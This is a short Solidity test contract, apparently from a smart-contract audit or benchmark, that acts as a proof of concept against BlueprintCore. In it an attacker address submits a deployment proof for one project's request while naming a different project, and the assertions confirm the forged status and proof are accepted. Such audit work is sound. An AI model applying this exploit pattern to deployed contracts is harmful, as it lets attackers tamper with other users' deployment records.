// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_23_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);

        bytes32 projectId_A = keccak256("projectA");
        bytes32 requestID_A = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId_A, "base64ProposalA", attacker, "https://server"
        );

        bytes32 projectId_B = keccak256("projectB");
        blueprint.createProjectIDAndDeploymentRequest(projectId_B, "base64ProposalB", "https://server");

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId_B, requestID_A, "proofData");

        (BlueprintCore.Status st, ) = blueprint.requestDeploymentStatus(requestID_A);
        assertEq(uint256(st), uint256(BlueprintCore.Status.GeneratedProof), "status not GeneratedProof");
        assertEq(blueprint.getDeploymentProof(requestID_A), "proofData", "proof not stored");
    }
}
